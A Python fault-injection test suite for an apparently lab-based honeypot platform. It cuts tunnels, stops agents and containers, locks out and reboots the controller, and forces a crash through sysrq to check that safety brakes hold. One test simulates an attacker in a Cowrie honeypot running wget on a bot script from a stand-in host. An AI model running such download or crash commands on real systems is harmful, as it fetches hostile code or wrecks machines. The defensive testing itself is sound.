"""Failures of the site. In none of them a honeypot has traffic without its brakes."""
import json
import re
import subprocess
import time

from common import (SENSORS, active, apply, events, expect, experiments, holoscope, inside, kubectl, now, on_sensors, pods, program, quick, session, ssh,
                    start_servers, status, together, wait_for)

SCRIPT = 77  # bytes of the answer for /bot.sh
BOOT = "cat /proc/sys/kernel/random/boot_id"
RUNSC = "sudo runsc --root /run/containerd/runsc/k8s.io"  # the sandboxes of the pods
HONEYPOTS = {"sensor-1": ["203.0.113.5:80", "203.0.113.70:22", "203.0.113.98:4444"],
             "sensor-2": ["198.51.100.112:80", "198.51.100.104:22", "198.51.100.66:4444"]}


def limits(sensor):
    rules = ssh(sensor, "sudo nft list table inet holoscope")
    return re.findall(r"@x_scan_\w+_client_connections \{ ip saddr ct count over (\d+)", rules)


def fetch(sensor):
    return inside(sensor, "ssh", "takeover.py", "fetch")["fetch"]


def cut(address):
    """Drop the packets of the tunnel to a sensor, in the network between it and the controller."""
    chain = f"type filter hook forward priority -10; ip daddr {address} udp sport 51820 drop; ip saddr {address} udp dport 51820 drop;"
    done = ssh("internet", f"sudo nft 'table ip cut {{ chain forward {{ {chain} }}; }}' && echo done")
    if done != "done":
        raise RuntimeError(f"the tunnel to {address} is not cut")


def join():
    ssh("internet", "sudo nft delete table ip cut")


def stopped_agent():
    """Without the agent of a sensor all outbound permissions expire. Honeypots keep their brakes, and a new pod stays silent."""
    off = json.dumps({"spec": {"template": {"spec": {"nodeSelector": {"stopped": "yes"}}}}})
    on = json.dumps({"spec": {"template": {"spec": {"nodeSelector": None}}}})
    kubectl(f"-n holoscope patch ds agent-sensor-2 -p '{off}'")
    kubectl("-n holoscope wait --for=delete pod -l holoscope.io/sensor=sensor-2 --timeout=40s")
    early, brakes = fetch("sensor-2"), limits("sensor-2")
    before = pods("scan")["sensor-2", "scan"]
    kubectl("-n sensor-2 delete pod -l holoscope.io/experiment=scan")
    wait_for("new pod", lambda: pods("scan").get(("sensor-2", "scan"), before) != before)
    seconds = wait_for("expiry", lambda: "elements" not in ssh("sensor-2", "sudo nft list map inet holoscope outbound"), 80)
    late, answers = fetch("sensor-2"), quick(*HONEYPOTS["sensor-2"])
    expect("without the agent the outbound access ends", (early, late) == (SCRIPT, None) and seconds is not None, f"{early} bytes, after {seconds} s {late}")
    expect("without the agent honeypots answer with their brakes, and a new pod stays silent", answers == ["open", "open", "silent"] and
           limits("sensor-2") == brakes != [], f"{answers}, {brakes}")
    kubectl(f"-n holoscope patch ds agent-sensor-2 -p '{on}'")
    seconds = wait_for("agent", lambda: quick(*HONEYPOTS["sensor-2"]) == ["open"] * 3, 60)
    expect("the agent starts again, and the new pod answers", seconds is not None, f"after {seconds} s")


def cut_tunnel():
    """A sensor without the cluster keeps its experiments, also if its agent restarts. It gets the changes afterwards."""
    start = now("sensor-1")
    cut("198.18.3.2")
    seconds = wait_for("silence", lambda: events("sensor-1", start, "cluster-silent"), 60)
    apply("scan", "--set brakes.client.concurrent=3")
    agent = ssh("sensor-1", "sudo k3s crictl ps -q --name '^agent$'")
    ssh("sensor-1", f"sudo k3s crictl stop {agent}")
    again = wait_for("agent", lambda: len(events("sensor-1", start, "agent-start")) == 1, 60)
    time.sleep(6)
    answers, file = quick(*HONEYPOTS["sensor-1"]), session_fetch()
    expect("without the tunnel a sensor keeps its experiments, also after a restart of its agent", seconds is not None and again is not None and
           answers == ["open"] * 3 and limits("sensor-1") == ["64"], f"silent after {seconds} s; {answers}, {limits('sensor-1')}")
    expect("without the tunnel the outbound access stays for its time", file, file)
    join()
    seconds = wait_for("change", lambda: limits("sensor-1") == ["3"], 120)
    expect("the change arrives with the tunnel", seconds is not None, f"after {seconds} s")


def stopped_honeypot():
    """A honeypot whose program accepts no connection fails its check. The sensor restarts its container and stores the event."""
    start = now("sensor-1")
    ((name, _),) = pods("scan")["sensor-1", "scan"]
    container = ssh("sensor-1", f"sudo k3s crictl ps -q --label io.kubernetes.pod.name={name}")
    # The system of the sandbox completes handshakes, and the stopped program takes no connection.
    stopped = ssh("sensor-1", f"{RUNSC} kill {container} STOP")
    seconds = wait_for("restart of the honeypot", lambda: events("sensor-1", start, "honeypot-restarted"), 180, 3)
    found = events("sensor-1", start, "honeypot-restarted")
    expect("a honeypot that accepts no connection is restarted, and the restart is a stored event", seconds is not None and
           [(e["honeypot"], e["pod"], e["added"]) for e in found] == [("scan", name, 1)] and found[0]["exit_code"] > 128,
           f"after {seconds} s: {found} {stopped}")
    again = active(("scan",), 90)
    kept = pods("scan").get(("sensor-1", "scan"), [])
    expect("the restarted honeypot keeps its pod and answers", again is not None and [n for n, _ in kept] == [name] and
           quick(HONEYPOTS["sensor-1"][2]) == ["open"], f"after {again} s, {kept}")


def hung_agent():
    """An agent whose main loop stands still fails its check. The sensor restarts it, and its start has the time of the silence."""
    start = now("sensor-2")
    container = ssh("sensor-2", "sudo k3s crictl ps -q --name '^agent$'")
    process = ssh("sensor-2", f"sudo k3s crictl inspect -o go-template --template '{{{{.info.pid}}}}' {container}")
    ssh("sensor-2", f"sudo kill -STOP {process}")
    seconds = wait_for("restart of the agent", lambda: events("sensor-2", start, "agent-start"), 420, 5)
    found = events("sensor-2", start, "agent-start")
    expect("an agent that ends no round is restarted, and its start has the silence", seconds is not None and found[0].get("silent", 0) >= 180,
           f"after {seconds} s: silent {[e.get('silent') for e in found]}")
    seconds = wait_for("outbound access", lambda: status("sensor-2")["ssh"]["outbound"] == "open", 60)
    expect("the restarted agent renews the outbound access", seconds is not None and quick(*HONEYPOTS["sensor-2"]) == ["open"] * 3, f"after {seconds} s")


def session_fetch():
    """Fetch a file through Cowrie: the cluster, which runs commands in a pod, has no way to the sensor."""
    return "echo lab" in session("203.0.113.70", "cd /tmp; wget http://payload.example/bot.sh; cat bot.sh")


def broken_access():
    """A change that locks everybody out of the controller ends by itself. In the lab its time is 20 seconds instead of 5 minutes."""
    files = "/etc/holoscope/rules.nft /etc/wireguard/control0.conf"
    before = ssh("controller", f"sudo sha256sum {files}")
    drop = "table inet holoscope {}; delete table inet holoscope; table inet holoscope { chain input { type filter hook input priority filter; policy drop; }; }"
    ssh("controller", "sudo systemd-run --quiet --collect sh -c '" +
        f"holoscope-undo arm 20; echo \"{drop}\" > /etc/holoscope/rules.nft; nft -f /etc/holoscope/rules.nft; "
        "sed -i s/^ListenPort.*/ListenPort=9/ /etc/wireguard/control0.conf; systemctl restart wg-quick@control0'")
    time.sleep(5)
    try:
        closed = ssh("controller", "echo open", timeout=6)
    except subprocess.TimeoutExpired:
        closed = "no answer"
    seconds = wait_for("access", lambda: ssh("controller", "echo open", timeout=6) == "open", 60)
    after = ssh("controller", f"sudo sha256sum {files}")
    expect("a change that locks everybody out is undone", closed != "open" and seconds is not None and before == after, f"{closed!r}, {seconds} s, {after == before}")
    begin = ssh("controller", "date -u +%Y-%m-%dT%H:%M:%SZ")
    expect("the sensors reach the controller again", wait_for("reports", lambda: all(e.get("reportedAt", "") > begin for e in experiments().values()), 150)
           is not None)


def restarted_controller():
    """The honeypots do not notice a restart of the controller. It loads its rules before its network starts."""
    before = ssh("controller", BOOT)
    ssh("controller", "sudo systemctl reboot")
    silent = []

    def returned():
        silent.extend(t for s in SENSORS for t, a in zip(HONEYPOTS[s], quick(*HONEYPOTS[s])) if a != "open")
        boot = ssh("controller", BOOT, timeout=10)
        return len(boot) == 36 and boot != before
    seconds = wait_for("restart", returned, 240)
    expect("the honeypots answer while the controller restarts", seconds is not None and not silent, f"{seconds} s, silent: {silent}")
    units = "holoscope-rules wg-quick@control0 k3s holoscope-collect.timer holoscope-upload.timer"
    services = wait_for("services", lambda: ssh("controller", f"systemctl is-active {units}").split() == ["active"] * 5, 200)
    expect("the services of the controller start", services is not None, f"after {services} s")
    rules, network = (int(ssh("controller", f"systemctl show -P ActiveEnterTimestampMonotonic {u}")) for u in ("holoscope-rules", "network.target"))
    expect("the rules of the controller are active before the network", 0 < rules < network, f"{(network - rules) / 1e6:.1f} s before")
    begin = ssh("controller", "date -u +%Y-%m-%dT%H:%M:%SZ")
    seconds = wait_for("reports", lambda: all(e.get("reportedAt", "") > begin for e in experiments().values()), 150)
    expect("all sensors report to the controller again", seconds is not None, f"after {seconds} s")


def power_failure():
    """A sensor loses its power just after a quarantine, finds a damaged recording, and has no controller when it starts."""
    folder = "/var/lib/holoscope/capture/active/traffic"
    old, start = ssh("sensor-2", BOOT), now("sensor-2")
    marker = f"before the failure {start}"
    ssh("internet", f"echo -n '{marker}' | nc -w 2 -s 192.0.2.80 198.51.100.66 4444")
    # The controller has restarted just before: a command reaches the agent when the sensor has its connection again.
    wait_for("quarantine", lambda: holoscope("sensor-2", "quarantine web") is not None and status("sensor-2")["web"]["quarantined"], 90)
    cut("198.51.100.2")
    ssh("sensor-2", f"sudo sh -c 'head -c 300000 /dev/urandom > {folder}/a; chown holoscope-capture: {folder}/a; sync {folder}/a {folder}; "
                    "(sleep 0.2; echo b > /proc/sysrq-trigger) > /dev/null 2>&1 &'", timeout=20)
    seconds = wait_for("start of the sensor", lambda: (b := ssh("sensor-2", BOOT, timeout=8)) != old and len(b) == 36, 120)
    capture = wait_for("capture", lambda: ssh("sensor-2", "systemctl is-active holoscope-rules holoscope-capture").split() == ["active"] * 2, 60)
    expect("a sensor starts its rules and its recording without the controller", capture is not None, f"start after {seconds} s")
    rules, network = (int(ssh("sensor-2", f"systemctl show -P ActiveEnterTimestampMonotonic {u}")) for u in ("holoscope-rules", "network.target"))
    expect("the rules of the sensor are active before the network", 0 < rules < network, f"{(network - rules) / 1e6:.1f} s before")
    time.sleep(25)
    answers = quick(*HONEYPOTS["sensor-2"])
    expect("its honeypots stay silent until the controller answers", answers == ["silent"] * 3, answers)
    join()
    seconds = wait_for("honeypots", lambda: quick(*HONEYPOTS["sensor-2"][1:]) == ["open"] * 2, 240)
    expect("the honeypots answer when the controller is back", seconds is not None and limits("sensor-2") == ["3"], f"after {seconds} s, {limits('sensor-2')}")
    time.sleep(4)
    expect("a quarantine survives a power failure", quick(HONEYPOTS["sensor-2"][0]) == ["silent"] and status("sensor-2")["web"]["quarantined"],
           status("sensor-2")["web"]["quarantined"])
    ssh("sensor-2", "sudo systemctl restart holoscope-capture")
    files, starts = (events("sensor-2", start, f"capture-{kind}", source="capture") for kind in ("file", "start"))
    damaged = [e for e in files if "unreadable" in e]
    expect("a damaged recording is kept and reported, and the recording goes on", len(damaged) == 1 and
           {e["recording"] for e in starts} == {"connections", "dropped", "traffic"}, damaged)
    # The controller fetches the file when it is finished, and the sensor then deletes it.
    found = [ssh(machine, f"sudo sh -c '{files}' | grep -c '{marker}'") for machine, files in (
        ("sensor-2", "cat /var/lib/holoscope/logs/*/scan-events-*.jsonl"),
        ("controller", "zstd -q -d -c /srv/holoscope/raw/logs/*/sensor=sensor-2/*/scan-events-*.jsonl.zst"))]
    expect("a log line from before a power failure is stored once", sorted(found) == ["0", "1"], found)
    seen = ssh("sensor-2", "cat > /tmp/flows.py; sudo find /var/lib/holoscope/capture/ready -name 'traffic-*' -newermt "
                           f"'{start}' -print0 | sudo xargs -0 python3 /tmp/flows.py", program("flows.py"), timeout=300)
    expect("the recording has the connections that nobody answered", "198.51.100.112 80 6" in seen, f"{len(seen)} characters")
    holoscope("sensor-2", "release web")
    expect("a person ends the quarantine", wait_for("release", lambda: quick(HONEYPOTS["sensor-2"][0]) == ["open"]) is not None)


def run():
    ssh("internet", "sudo nft delete table ip cut 2>/dev/null")
    start_servers()
    on_sensors(lambda s: [holoscope(s, f"release {n}") for n in ("ssh", "web", "scan")])
    active()
    wait_for("answers", lambda: quick(*HONEYPOTS["sensor-1"], *HONEYPOTS["sensor-2"]) == ["open"] * 6)
    wait_for("outbound access", lambda: all(status(s)["ssh"]["outbound"] == "open" for s in SENSORS))
    time.sleep(4)
    together(stopped_agent, cut_tunnel)
    active()
    together(stopped_honeypot, hung_agent)
    active()
    wait_for("outbound access", lambda: all(status(s)["ssh"]["outbound"] == "open" for s in SENSORS))
    broken_access()
    restarted_controller()
    power_failure()
    apply("scan")
    active()
    on_sensors(lambda s: wait_for("former brake", lambda: limits(s) == ["64"], 20))
